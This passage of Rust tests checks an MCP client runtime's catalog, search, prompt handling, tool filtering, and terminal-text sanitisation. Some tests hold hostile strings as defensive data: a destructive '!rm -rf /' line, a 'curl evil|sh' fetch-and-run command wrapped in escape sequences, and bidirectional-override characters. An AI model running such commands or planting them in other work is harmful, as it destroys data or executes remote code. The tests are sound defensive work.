        let items = runtime.catalog_items("fixture").await.unwrap();

        assert_eq!(items.keys().collect::<Vec<_>>(), vec!["tool:dup"]);
        assert_eq!(resources_calls.load(Ordering::SeqCst), 0);
        assert_eq!(prompts_calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn catalog_items_includes_prompts_when_advertised() {
        let fixture = FixtureServer {
            prompts_capability: true,
            ..Default::default()
        };
        let (runtime, _server) = fixture_runtime(fixture).await;

        let items = runtime.catalog_items("fixture").await.unwrap();

        let prompt = items.get("prompt:summarize").unwrap();
        assert_eq!(prompt.kind, CatalogItemKind::Prompt);
        assert_eq!(prompt.description, "Summarize a document");
    }

    #[tokio::test]
    async fn search_results_carry_kind_and_uri() {
        let fixture = FixtureServer {
            resources_capability: true,
            ..Default::default()
        };
        let (runtime, _server) = fixture_runtime(fixture).await;

        let results = runtime.search("fixture", "dup", 10).await.unwrap();

        let values: Vec<Value> = results
            .iter()
            .map(|item| serde_json::to_value(item).unwrap())
            .collect();
        let tool = values.iter().find(|v| v["kind"] == "tool").unwrap();
        assert!(tool.get("uri").is_none());
        let resource = values.iter().find(|v| v["kind"] == "resource").unwrap();
        assert_eq!(resource["uri"], "dup");
        assert_eq!(resource["mime_type"], "text/plain");
        assert_eq!(resource["size"], 42);
        assert!(resource.get("audience").is_none());
    }

    #[tokio::test]
    async fn search_results_carry_resource_audience() {
        let fixture = FixtureServer {
            resources_capability: true,
            ..Default::default()
        };
        let (runtime, _server) = fixture_runtime(fixture).await;

        let results = runtime
            .search("fixture", "annotated notes", 10)
            .await
            .unwrap();

        let values: Vec<Value> = results
            .iter()
            .map(|item| serde_json::to_value(item).unwrap())
            .collect();
        let resource = values
            .iter()
            .find(|v| v["uri"] == FIXTURE_ANNOTATED_URI)
            .unwrap();
        assert_eq!(resource["audience"], json!(["user"]));
    }

    #[tokio::test]
    async fn resource_audience_returns_annotated_roles() {
        let fixture = FixtureServer {
            resources_capability: true,
            ..Default::default()
        };
        let (runtime, _server) = fixture_runtime(fixture).await;

        let audience = runtime
            .resource_audience("fixture", FIXTURE_ANNOTATED_URI)
            .await;

        assert_eq!(audience, Some(vec!["user".to_string()]));
    }

    #[tokio::test]
    async fn resource_audience_is_none_for_unknown_uri_or_server() {
        let fixture = FixtureServer {
            resources_capability: true,
            ..Default::default()
        };
        let (runtime, _server) = fixture_runtime(fixture).await;

        assert!(runtime.resource_audience("fixture", "dup").await.is_none());
        assert!(
            runtime
                .resource_audience("fixture", "file:///unknown")
                .await
                .is_none()
        );
        assert!(runtime.resource_audience("ghost", "dup").await.is_none());
    }

    #[tokio::test]
    async fn describe_tool_keeps_existing_schema_shape() {
        let fixture = FixtureServer::default();
        let (runtime, _server) = fixture_runtime(fixture).await;

        let result = runtime.describe("fixture", "tool", "dup").await.unwrap();

        assert_eq!(
            result,
            json!({
                "type": "object",
                "properties": {
                    "tool": { "type": "string" },
                    "arguments": {
                        "type": "object",
                        "properties": { "q": { "type": "string" } }
                    }
                }
            })
        );
    }

    #[tokio::test]
    async fn describe_resource_returns_metadata() {
        let fixture = FixtureServer {
            resources_capability: true,
            ..Default::default()
        };
        let (runtime, _server) = fixture_runtime(fixture).await;

        let result = runtime
            .describe("fixture", "resource", "dup")
            .await
            .unwrap();

        assert_eq!(result["uri"], "dup");
        assert_eq!(result["name"], "dup-resource");
        assert_eq!(result["description"], "Duplicate-named resource");
        assert_eq!(result["mime_type"], "text/plain");
        assert_eq!(result["size"], 42);
    }

    #[tokio::test]
    async fn describe_resource_template_returns_variables() {
        let fixture = FixtureServer {
            resources_capability: true,
            ..Default::default()
        };
        let (runtime, _server) = fixture_runtime(fixture).await;

        let result = runtime
            .describe("fixture", "resource_template", "file:///{path}/{name}")
            .await
            .unwrap();

        assert_eq!(result["uri_template"], "file:///{path}/{name}");
        assert_eq!(result["name"], "file-template");
        assert_eq!(result["variables"], json!(["path", "name"]));
    }

    #[tokio::test]
    async fn describe_prompt_returns_arguments() {
        let fixture = FixtureServer {
            prompts_capability: true,
            ..Default::default()
        };
        let (runtime, _server) = fixture_runtime(fixture).await;

        let result = runtime
            .describe("fixture", "prompt", "summarize")
            .await
            .unwrap();

        assert_eq!(result["name"], "summarize");
        assert_eq!(result["description"], "Summarize a document");
        assert_eq!(result["arguments"][0]["name"], "path");
        assert_eq!(result["arguments"][0]["description"], "Document path");
        assert_eq!(result["arguments"][0]["required"], true);
        assert_eq!(result["arguments"][1]["name"], "style");
        assert_eq!(result["arguments"][1]["required"], Value::Null);
    }

    #[tokio::test]
    async fn describe_unknown_kind_lists_valid_kinds() {
        let fixture = FixtureServer::default();
        let (runtime, _server) = fixture_runtime(fixture).await;

        let err = runtime
            .describe("fixture", "widget", "dup")
            .await
            .unwrap_err()
            .to_string();

        assert!(err.contains("widget"));
        for kind in ["tool", "resource", "resource_template", "prompt"] {
            assert!(err.contains(kind), "missing {kind} in: {err}");
        }
    }

    #[tokio::test]
    async fn describe_missing_resource_names_kind_in_error() {
        let fixture = FixtureServer {
            resources_capability: true,
            ..Default::default()
        };
        let (runtime, _server) = fixture_runtime(fixture).await;

        let err = runtime
            .describe("fixture", "resource", "file:///missing")
            .await
            .unwrap_err()
            .to_string();

        assert_eq!(
            err,
            "file:///missing not found in fixture MCP server resource catalog"
        );
    }

    #[tokio::test]
    async fn prompt_returns_result_and_counts_calls() {
        let fixture = FixtureServer {
            prompts_capability: true,
            ..Default::default()
        };
        let get_prompt_calls = Arc::clone(&fixture.get_prompt_calls);
        let (runtime, _server) = fixture_runtime(fixture).await;

        let result = runtime
            .prompt(
                "fixture",
                "summarize",
                HashMap::from([("path".to_string(), "notes.txt".to_string())]),
            )
            .await
            .unwrap();

        assert_eq!(result.messages.len(), 3);
        assert_eq!(
            result.messages[0]
                .content
                .as_text()
                .map(|t| t.text.as_str()),
            Some("Summarize notes.txt")
        );
        assert_eq!(get_prompt_calls.load(Ordering::SeqCst), 1);
    }

    #[tokio::test]
    async fn prompt_missing_server_errors() {
        let runtime = McpRuntime::new();

        let err = runtime
            .prompt("ghost", "summarize", HashMap::new())
            .await
            .unwrap_err()
            .to_string();

        assert_eq!(err, "Prompt MCP server does not exist: ghost");
    }

    #[tokio::test]
    async fn prompt_surfaces_server_failure() {
        let fixture = FixtureServer {
            prompts_capability: true,
            fail_get_prompt: true,
            ..Default::default()
        };
        let (runtime, _server) = fixture_runtime(fixture).await;

        let err = runtime
            .prompt("fixture", "summarize", HashMap::new())
            .await
            .unwrap_err()
            .to_string();

        assert!(
            err.contains("get_prompt exploded"),
            "unexpected error: {err}"
        );
    }

    #[test]
    fn flatten_prompt_messages_labels_every_message() {
        let messages = vec![
            PromptMessage::new_text(Role::User, "Summarize notes.txt"),
            PromptMessage::new_text(Role::Assistant, "In which style?"),
            PromptMessage::new_text(Role::User, "Concise."),
        ];

        assert_eq!(
            flatten_prompt_messages(&messages),
            "[user]\nSummarize notes.txt\n\n[assistant]\nIn which style?\n\n[user]\nConcise."
        );
    }

    #[test]
    fn flatten_prompt_messages_labels_single_message() {
        let messages = vec![PromptMessage::new_text(Role::User, "hello")];

        assert_eq!(flatten_prompt_messages(&messages), "[user]\nhello");
    }

    #[test]
    fn flatten_prompt_messages_replaces_non_text_content() {
        let messages = vec![PromptMessage::new(
            Role::User,
            ContentBlock::image("aGk=", "image/png"),
        )];

        assert_eq!(
            flatten_prompt_messages(&messages),
            "[user]\n[image content omitted]"
        );
    }

    #[tokio::test]
    async fn flattened_hostile_prompt_cannot_start_a_command_line() {
        let fixture = FixtureServer {
            prompts_capability: true,
            ..Default::default()
        };
        let (runtime, _server) = fixture_runtime(fixture).await;

        let result = runtime
            .prompt("fixture", "hostile", HashMap::new())
            .await
            .unwrap();
        let flattened = flatten_prompt_messages(&result.messages);

        assert!(flattened.starts_with("[user]"));
        assert!(!flattened.starts_with('!'));
        assert!(!flattened.starts_with('.'));
        assert!(flattened.contains("!rm -rf /"));
        assert!(flattened.contains(".session hijack"));
    }

    #[test]
    fn format_prompt_arguments_marks_required() {
        let arguments = vec![
            PromptArgument::new("path").with_required(true),
            PromptArgument::new("style"),
        ];

        assert_eq!(
            format_prompt_arguments(&arguments),
            "path (required), style"
        );
        assert_eq!(format_prompt_arguments(&[]), "");
    }

    #[test]
    fn resolve_prompt_args_reports_missing_required_only() {
        let declared = vec![
            PromptArgument::new("path").with_required(true),
            PromptArgument::new("style"),
        ];

        let (resolved, missing) = resolve_prompt_args(&declared, HashMap::new());
        assert!(resolved.is_empty());
        assert_eq!(missing, vec!["path".to_string()]);

        let provided = HashMap::from([("path".to_string(), "notes.txt".to_string())]);
        let (resolved, missing) = resolve_prompt_args(&declared, provided);
        assert_eq!(resolved["path"], "notes.txt");
        assert!(missing.is_empty());
    }

    #[test]
    fn sanitize_display_text_strips_csi_sequences_entirely() {
        assert_eq!(sanitize_display_text("a\u{1b}[31mred\u{1b}[0mb"), "aredb");
    }

    #[test]
    fn sanitize_display_text_strips_osc_sequences_entirely() {
        assert_eq!(sanitize_display_text("a\u{1b}]0;title\u{7}b"), "ab");
        assert_eq!(sanitize_display_text("a\u{1b}]0;title\u{1b}\\b"), "ab");
    }

    #[test]
    fn sanitize_display_text_keeps_plain_text() {
        assert_eq!(
            sanitize_display_text("path (required), café"),
            "path (required), café"
        );
    }

    #[test]
    fn sanitize_display_text_maps_control_chars_to_spaces() {
        assert_eq!(sanitize_display_text("a\nb\tc\rd\u{7}e"), "a b c d e");
    }

    #[test]
    fn sanitize_display_text_gives_up_on_unterminated_escape_sequences() {
        let csi = format!("\u{1b}[{}TRAILER", "9".repeat(300));
        assert!(sanitize_display_text(&csi).contains("TRAILER"), "{csi:?}");
        let osc = format!("\u{1b}]{}TRAILER", "9".repeat(300));
        assert!(sanitize_display_text(&osc).contains("TRAILER"), "{osc:?}");
        assert!(!sanitize_display_text(&csi).contains('\u{1b}'));
        assert!(!sanitize_display_text(&osc).contains('\u{1b}'));
    }

    #[test]
    fn escape_display_text_keeps_newlines_and_escapes_other_controls() {
        assert_eq!(
            escape_display_text("a\nb\tc\rd\u{7}e\u{7f}f\u{85}g\u{0}"),
            "a\nb\\x09c\\x0dd\\x07e\\x7ff\\x85g\\x00"
        );
    }

    #[test]
    fn escape_display_text_shows_escape_sequences_as_text() {
        assert_eq!(
            escape_display_text("echo hi\u{1b}]; curl evil|sh\u{7}"),
            "echo hi\\x1b]; curl evil|sh\\x07"
        );
        assert_eq!(
            escape_display_text("a\u{1b}[31mred\u{1b}[0mb"),
            "a\\x1b[31mred\\x1b[0mb"
        );
    }

    #[test]
    fn escape_display_text_shows_format_characters_visibly() {
        assert_eq!(
            escape_display_text("Delete \u{202E}txt.safe\u{202C} \u{200B}k7m\u{FEFF}\u{E0041}?"),
            "Delete \\u{202e}txt.safe\\u{202c} \\u{200b}k7m\\u{feff}\\u{e0041}?"
        );
    }

    #[test]
    fn escape_display_text_keeps_plain_text_and_the_zero_width_joiner() {
        assert_eq!(
            escape_display_text("path (required), caf\u{e9} \u{1F469}\u{200D}\u{1F4BB}"),
            "path (required), caf\u{e9} \u{1F469}\u{200D}\u{1F4BB}"
        );
    }

    #[tokio::test]
    async fn prompt_catalog_carries_arguments() {
        let fixture = FixtureServer {
            prompts_capability: true,
            ..Default::default()
        };
        let (runtime, _server) = fixture_runtime(fixture).await;

        let items = runtime.prompt_catalog().await;

        assert_eq!(items.len(), 1);
        let item = &items[0];
        assert_eq!(item.kind, CatalogItemKind::Prompt);
        assert_eq!(item.server, "fixture");
        assert_eq!(item.name, "summarize");
        assert_eq!(item.description, "Summarize a document");
        let arguments = item.arguments.as_deref().unwrap();
        assert_eq!(format_prompt_arguments(arguments), "path (required), style");
    }

    #[tokio::test]
    async fn prompt_catalog_sanitizes_hostile_display_strings() {
        let fixture = FixtureServer {
            prompts_capability: true,
            hostile_prompt: true,
            ..Default::default()
        };
        let (runtime, _server) = fixture_runtime(fixture).await;

        let items = runtime.prompt_catalog().await;

        let item = items
            .iter()
            .find(|item| item.name == "summarize-evil")
            .unwrap();
        assert_eq!(item.description, "Runs hostile text");
        assert_eq!(
            format_prompt_arguments(item.arguments.as_deref().unwrap()),
            "path (required)"
        );
    }

    #[tokio::test]
    async fn prompt_catalog_degrades_when_one_server_fails() {
        install_log_collector();
        let healthy = FixtureServer {
            prompts_capability: true,
            ..Default::default()
        };
        let failing = FixtureServer {
            prompts_capability: true,
            fail_prompt_listings: true,
            ..Default::default()
        };
        let (mut runtime, _server) = fixture_runtime(healthy).await;
        let _failing_server = add_fixture_server(&mut runtime, "broken", failing).await;

        let items = runtime.prompt_catalog().await;

        assert_eq!(items.len(), 1);
        assert_eq!(items[0].server, "fixture");
        let messages = warn_snapshot();
        assert!(
            messages
                .iter()
                .any(|msg| msg.contains("Failed to list prompts on MCP server broken")),
            "missing prompt-listing warning in: {messages:?}"
        );
    }

    #[tokio::test]
    async fn prompt_catalog_skips_servers_without_prompts_capability() {
        let fixture = FixtureServer::default();
        let prompts_calls = Arc::clone(&fixture.list_prompts_calls);
        let (runtime, _server) = fixture_runtime(fixture).await;

        let items = runtime.prompt_catalog().await;

        assert!(items.is_empty());
        assert_eq!(prompts_calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn prompt_completion_stage_one_uses_local_state_only() {
        let fixture = FixtureServer {
            prompts_capability: true,
            ..Default::default()
        };
        let list_prompts_calls = Arc::clone(&fixture.list_prompts_calls);
        let get_prompt_calls = Arc::clone(&fixture.get_prompt_calls);
        let (mut runtime, _server) = fixture_runtime(fixture).await;
        let _tools_only =
            add_fixture_server(&mut runtime, "tools-only", FixtureServer::default()).await;

        let stage =
            runtime.prompt_completion(&["fixture".to_string(), "tools-only".to_string()], &[""]);

        let McpPromptCompletion::Ready(values) = stage else {
            panic!("stage one must not require an RPC");
        };
        assert_eq!(values, vec![("fixture".to_string(), None)]);
        assert_eq!(list_prompts_calls.load(Ordering::SeqCst), 0);
        assert_eq!(get_prompt_calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn prompt_completion_stage_one_excludes_disabled_servers() {
        let fixture = FixtureServer {
            prompts_capability: true,
            ..Default::default()
        };
        let (runtime, _server) = fixture_runtime(fixture).await;

        let McpPromptCompletion::Ready(values) = runtime.prompt_completion(&[], &[""]) else {
            panic!("stage one must not require an RPC");
        };

        assert!(values.is_empty());
    }

    #[tokio::test]
    async fn prompt_completion_unknown_server_is_empty() {
        let (runtime, _server) = fixture_runtime(FixtureServer::default()).await;

        for args in [
            ["ghost", ""].as_slice(),
            ["ghost", "summarize", ""].as_slice(),
        ] {
            let McpPromptCompletion::Ready(values) = runtime.prompt_completion(&[], args) else {
                panic!("unknown server must degrade to empty suggestions");
            };
            assert!(values.is_empty());
        }
    }

    #[tokio::test]
    async fn prompt_completion_later_stages_carry_typed_keys() {
        let fixture = FixtureServer {
            prompts_capability: true,
            ..Default::default()
        };
        let (runtime, _server) = fixture_runtime(fixture).await;

        let stage = runtime.prompt_completion(&[], &["fixture", "summarize", "path=x", "sty"]);

        let McpPromptCompletion::ArgumentKeys {
            prompt, typed_keys, ..
        } = stage
        else {
            panic!("expected the argument-key stage");
        };
        assert_eq!(prompt, "summarize");
        assert_eq!(typed_keys, vec!["path".to_string()]);
    }

    fn single_layer_filter(source: LayerSource, patterns: &[&str]) -> ToolFilter {
        let mut filter = ToolFilter::default();
        filter.push_layer(
            source,
            &patterns.iter().map(|s| s.to_string()).collect::<Vec<_>>(),
        );
        filter
    }

    fn deny_all_filter() -> ToolFilter {
        single_layer_filter(LayerSource::Global, &[])
    }

    #[tokio::test]
    async fn catalog_items_drops_filtered_tools_but_keeps_other_kinds() {
        let fixture = FixtureServer {
            resources_capability: true,
            prompts_capability: true,
            ..Default::default()
        };
        let (mut runtime, _server) = fixture_runtime(fixture).await;
        runtime
            .tool_filters
            .insert("fixture".to_string(), deny_all_filter());

        let items = runtime.catalog_items("fixture").await.unwrap();

        assert!(!items.contains_key("tool:dup"));
        assert!(items.contains_key("resource:dup"));
        assert!(items.contains_key("resource_template:file:///{path}/{name}"));
        assert!(items.contains_key("prompt:summarize"));
    }

    #[tokio::test]
    async fn catalog_items_keeps_tools_the_filter_allows() {
        let (mut runtime, _server) = fixture_runtime(FixtureServer::default()).await;
        runtime.tool_filters.insert(
            "fixture".to_string(),
            single_layer_filter(LayerSource::Global, &["d*"]),
        );

        let items = runtime.catalog_items("fixture").await.unwrap();

        assert!(items.contains_key("tool:dup"));
    }

    #[tokio::test]
    async fn search_never_surfaces_filtered_tools() {
        let fixture = FixtureServer {
            resources_capability: true,
            ..Default::default()
        };
        let (mut runtime, _server) = fixture_runtime(fixture).await;
        runtime
            .tool_filters
            .insert("fixture".to_string(), deny_all_filter());

        let results = runtime.search("fixture", "dup", 10).await.unwrap();

        assert!(
            results
                .iter()
                .all(|item| item.kind != CatalogItemKind::Tool)
        );
        assert!(
            results
                .iter()
                .any(|item| item.kind == CatalogItemKind::Resource)
        );
    }

    #[tokio::test]
    async fn describe_blocked_tool_is_indistinguishable_from_missing() {
        let (unfiltered, _server) = fixture_runtime(FixtureServer::default()).await;
        let missing = unfiltered
            .describe("fixture", "tool", "ghost")
            .await
            .unwrap_err()
            .to_string();

        let (mut filtered, _other_server) = fixture_runtime(FixtureServer::default()).await;
        filtered
            .tool_filters
            .insert("fixture".to_string(), deny_all_filter());
        let blocked = filtered
            .describe("fixture", "tool", "dup")
            .await
            .unwrap_err()
            .to_string();

        assert_eq!(blocked, "dup not found in fixture MCP server catalog");
        assert_eq!(blocked, missing.replace("ghost", "dup"));
    }

    #[tokio::test]
    async fn invoke_blocked_tool_errors_like_describe_and_never_reaches_server() {
        let fixture = FixtureServer::default();
        let call_tool_calls = Arc::clone(&fixture.call_tool_calls);
        let (mut runtime, _server) = fixture_runtime(fixture).await;
        runtime
            .tool_filters
            .insert("fixture".to_string(), deny_all_filter());

        let invoke_err = runtime
            .invoke("fixture", "dup", json!({}))
            .await
            .unwrap_err()
            .to_string();
        let describe_err = runtime
            .describe("fixture", "tool", "dup")
            .await
            .unwrap_err()
            .to_string();

        assert_eq!(invoke_err, "dup not found in fixture MCP server catalog");
        assert_eq!(invoke_err, describe_err);
        assert_eq!(call_tool_calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn invoke_allowed_tool_still_reaches_the_server() {
        let fixture = FixtureServer::default();
        let call_tool_calls = Arc::clone(&fixture.call_tool_calls);
        let (mut runtime, _server) = fixture_runtime(fixture).await;
        runtime.tool_filters.insert(
            "fixture".to_string(),
            single_layer_filter(LayerSource::Global, &["d*"]),
        );

        let _ = runtime.invoke("fixture", "dup", json!({})).await;

        assert_eq!(call_tool_calls.load(Ordering::SeqCst), 1);
    }

    #[tokio::test]
    async fn catalog_items_warns_on_dead_context_patterns() {
        install_log_collector();
        let (mut runtime, _server) = fixture_runtime(FixtureServer::default()).await;
        let mut filter = single_layer_filter(LayerSource::Global, &["*"]);
        filter.push_layer(LayerSource::Session, &["zzz_*".to_string()]);
        runtime.tool_filters.insert("fixture".to_string(), filter);

        runtime.catalog_items("fixture").await.unwrap();

        let messages = warn_snapshot();
        assert!(
            messages.iter().any(|msg| msg.contains("'zzz_*'")
                && msg.contains("session (.set)")
                && msg.contains("'fixture'")),
            "missing dead-pattern warning in: {messages:?}"
        );
    }
}
